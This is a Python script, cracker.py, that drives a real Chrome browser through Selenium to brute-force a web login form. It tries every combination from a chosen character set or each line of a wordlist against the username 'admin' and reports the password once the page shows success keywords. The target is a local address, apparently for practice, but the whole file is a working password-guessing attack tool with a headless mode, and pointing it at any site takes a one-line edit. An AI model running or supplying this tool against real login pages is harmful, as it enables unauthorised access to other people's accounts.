import time
import sys
import string
import itertools
import argparse

from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.common.exceptions import NoSuchElementException, TimeoutException

# ============================================================
# CONFIGURATION - Edit these to match your local page setup
# ============================================================
TARGET_URL = "http://127.0.0.1:5000"
USERNAME = "admin"

# The HTML 'name' or 'id' attributes of your form fields.
# Right-click the input on your page → Inspect to find these.
USERNAME_FIELD_ID = "username"   # e.g. <input name="username"> or <input id="username">
PASSWORD_FIELD_ID = "password"
SUBMIT_BUTTON_ID  = "submit"     # name/id of the submit button, or see SUBMIT_BY below

# How to locate the fields — change to By.NAME if using name= attribute
USERNAME_BY = By.NAME
PASSWORD_BY = By.NAME
SUBMIT_BY   = By.NAME

# Words/phrases that appear in the page source after a SUCCESSFUL login
SUCCESS_INDICATORS = [
    "welcome",
    "dashboard",
    "logout",
    "logged in",
    "success",
]

# Character sets available for password generation
CHARSETS = {
    "lowercase":    string.ascii_lowercase,
    "uppercase":    string.ascii_uppercase,
    "digits":       string.digits,
    "symbols":      string.punctuation,
    "alphanumeric": string.ascii_letters + string.digits,
    "all":          string.ascii_letters + string.digits + string.punctuation,
}




def make_driver(headless: bool) -> webdriver.Chrome:
    """Create and return a Chrome WebDriver instance."""
    opts = Options()
    if headless:
        opts.add_argument("--headless=new")
    opts.add_argument("--no-sandbox")
    opts.add_argument("--disable-dev-shm-usage")
    opts.add_argument("--log-level=3")          # suppress Chrome noise
    return webdriver.Chrome(options=opts)


def is_success(driver: webdriver.Chrome) -> bool:
    """Return True if the current page looks like a successful login."""
    page = driver.page_source.lower()
    return any(indicator in page for indicator in SUCCESS_INDICATORS)


def try_password(driver: webdriver.Chrome, password: str) -> bool:
    """
    Navigate to the login page, fill in credentials, submit, and
    return True if the login succeeded.
    """
    driver.get(TARGET_URL)

    wait = WebDriverWait(driver, 5)

    # Wait for and fill username field
    user_field = wait.until(EC.presence_of_element_located((USERNAME_BY, USERNAME_FIELD_ID)))
    user_field.clear()
    user_field.send_keys(USERNAME)

    # Fill password field
    pass_field = driver.find_element(PASSWORD_BY, PASSWORD_FIELD_ID)
    pass_field.clear()
    pass_field.send_keys(password)

    # Click submit
    driver.find_element(SUBMIT_BY, SUBMIT_BUTTON_ID).click()

    # Brief wait for page to respond
    time.sleep(0.3)

    return is_success(driver)


def generate_passwords(charset_name: str, min_len: int, max_len: int):
    """Yield every combination of characters for lengths min_len to max_len."""
    charset = CHARSETS.get(charset_name)
    if not charset:
        print(f"[ERROR] Unknown charset '{charset_name}'. Choose from: {', '.join(CHARSETS)}")
        sys.exit(1)
    for length in range(min_len, max_len + 1):
        for combo in itertools.product(charset, repeat=length):
            yield "".join(combo)


def load_wordlist(path: str):
    """Yield passwords from a file, one per line."""
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line:
                    yield line
    except FileNotFoundError:
        print(f"[ERROR] Wordlist file '{path}' not found.")
        sys.exit(1)


def cracker(password_gen, delay: float = 0, headless: bool = False):
    print(f"[*] Target   : {TARGET_URL}")
    print(f"[*] Username : {USERNAME}")
    print(f"[*] Delay    : {delay}s between attempts")
    print(f"[*] Headless : {headless}")
    print("-" * 50)

    driver = make_driver(headless)
    start_time = time.time()
    attempts = 0

    try:
        for password in password_gen:
            attempts += 1

            try:
                success = try_password(driver, password)
            except (NoSuchElementException, TimeoutException) as e:
                print(f"[ERROR] Could not find a form element: {e}")
                print("        Check USERNAME_FIELD_ID / PASSWORD_FIELD_ID / SUBMIT_BUTTON_ID in config.")
                break
            except Exception as e:
                print(f"[ERROR] Unexpected error on attempt {attempts}: {e}")
                break

            if success:
                elapsed = time.time() - start_time
                print(f"\n[+] PASSWORD FOUND!")
                print(f"    Password : {password}")
                print(f"    Attempts : {attempts}")
                print(f"    Time     : {elapsed:.2f} seconds")
                input("\nPress Enter to close the browser...")
                return password

            print(f"[-] Attempt {attempts}: '{password}'")

            if delay > 0:
                time.sleep(delay)

    finally:
        driver.quit()

    elapsed = time.time() - start_time
    print(f"\n[!] Password not found.")
    print(f"    Attempts : {attempts}")
    print(f"    Time     : {elapsed:.2f} seconds")
    return None


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="Brute force a local login page using a real browser (Selenium).",
        formatter_class=argparse.RawTextHelpFormatter,
        epilog=f"""
Examples:
  # Brute force all lowercase passwords 1-4 chars long
  python cracker.py --charset lowercase --min-len 1 --max-len 4

  # Digits only, 4 chars (e.g. a 4-digit PIN), 0.5s delay
  python cracker.py --charset digits --min-len 4 --max-len 4 --delay 0.5

  # Use a wordlist file
  python cracker.py --wordlist passwords.txt

  # Run headless (no visible browser window)
  python cracker.py --charset lowercase --min-len 1 --max-len 3 --headless

Available charsets:
  lowercase    — a-z
  uppercase    — A-Z
  digits       — 0-9
  symbols      — punctuation / special characters
  alphanumeric — a-z, A-Z, 0-9
  all          — everything above combined
        """
    )

    mode = parser.add_mutually_exclusive_group(required=True)
    mode.add_argument("--charset",  type=str, help="Character set to generate passwords from")
    mode.add_argument("--wordlist", type=str, help="Path to a wordlist file (one password per line)")

    parser.add_argument("--min-len",  type=int,   default=1,     help="Minimum password length (with --charset, default: 1)")
    parser.add_argument("--max-len",  type=int,   default=4,     help="Maximum password length (with --charset, default: 4)")
    parser.add_argument("--delay",    type=float, default=0,     help="Seconds to wait between attempts (default: 0)")
    parser.add_argument("--headless", action="store_true",       help="Run Chrome in headless mode (no browser window)")

    args = parser.parse_args()

    if args.charset:
        passwords = generate_passwords(args.charset, args.min_len, args.max_len)
    else:
        passwords = load_wordlist(args.wordlist)

    cracker(passwords, delay=args.delay, headless=args.headless)